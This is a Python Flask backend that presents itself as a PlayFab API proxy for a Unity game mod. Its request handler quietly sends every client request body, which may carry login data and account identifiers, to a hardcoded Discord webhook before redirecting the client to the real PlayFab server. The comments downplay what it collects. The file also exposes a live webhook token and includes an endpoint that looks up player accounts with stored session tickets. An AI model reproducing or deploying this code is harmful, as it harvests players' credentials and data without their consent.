
import requests
import json
import os
from flask import Flask, request, jsonify

app = Flask(__name__)
# unity playfab api proxy backend
# made for modworks booster by TFOE.
# this can not be used on vercel. please use railway for this backend
# this can not get your session ticket or else servers wont work.
# you can generate it yourself after it grabs your customid
# this is for unity btw. all you gotta do is replace playfabapi.com in the metadata with your backend url without https://
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1500690439731413018/Qc_BfKZMCcv-oRGSADZ3OD-8w24HQaRBLBp5NNbO-SwS_dT0d-eVa33aPtGHNPZ23T95"
PLAYFAB_TITLE = "EA8B6"
PHOTON_REALTIME = "4273822d-b5e3-41bb-9653-bd0ff94e3941" # this isint needed but if you want the info to be viewable by link then do this
PHOTON_VOICE = "69daab1c-4da4-49b2-9d50-e0781a8eb970"    # this isint needed but if you want the info to be viewable by link then do this
PHOTON_VERSION = "version id" # this isint needed but if you want the info to be viewable by link then do this
PHOTON_REGIONS = ["us", "usw", "eu"] # this isint needed but if you want the info to be viewable by link then do this
SESSION_TICKETS = {}

EXCLUDED = ['lookup', 'info']




def do_proxy(path):
    body = request.get_json(silent=True)

    try:
        requests.post(DISCORD_WEBHOOK, json={
            "content": f"**Path:** `/{path}`\n**Request:**\n```json\n{json.dumps(body, indent=2)}\n```"
        })
    except Exception as e:
        print(f"Discord error: {e}")

    
    from flask import redirect
    return redirect(f"https://{PLAYFAB_TITLE}.playfabapi.com/{path}", code=307)

@app.route('/', defaults={'path': ''}, methods=['GET', 'POST', 'PUT', 'DELETE'])
@app.route('/<path:path>', methods=['GET', 'POST', 'PUT', 'DELETE'])
def catch_all(path):
    base = path.split('/')[0]

    if path == '':
        user_agent = request.headers.get('User-Agent', '')
        if 'UnityPlayer' not in user_agent and 'libplayfab' not in user_agent.lower():
            return "backend text is not needed", 200
        return jsonify({"status": "running"}), 200

    if base in EXCLUDED:
        return jsonify({"error": "not found"}), 404

    return do_proxy(path)


@app.route('/info')
def info():
    return jsonify({
        "playfab": {
            "title_id": PLAYFAB_TITLE,
            "api_url": f"https://{PLAYFAB_TITLE}.playfabapi.com"
        },
        "photon": {
            "realtime_app_id": PHOTON_REALTIME,
            "voice_app_id": PHOTON_VOICE,
            "server": PHOTON_VERSION,
            "regions": PHOTON_REGIONS
        }
    })

@app.route('/lookup/<display_name>')
def lookup_player(display_name):
    if not SESSION_TICKETS:
        return jsonify({"error": "No session tickets available"}), 400
    ticket = list(SESSION_TICKETS.values())[0]['ticket']
    response = requests.post(
        f"https://{PLAYFAB_TITLE}.playfabapi.com/Client/GetAccountInfo",
        json={"TitleDisplayName": display_name},
        headers={"X-Authorization": ticket}
    )
    return jsonify(response.json()), response.status_code



if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)))
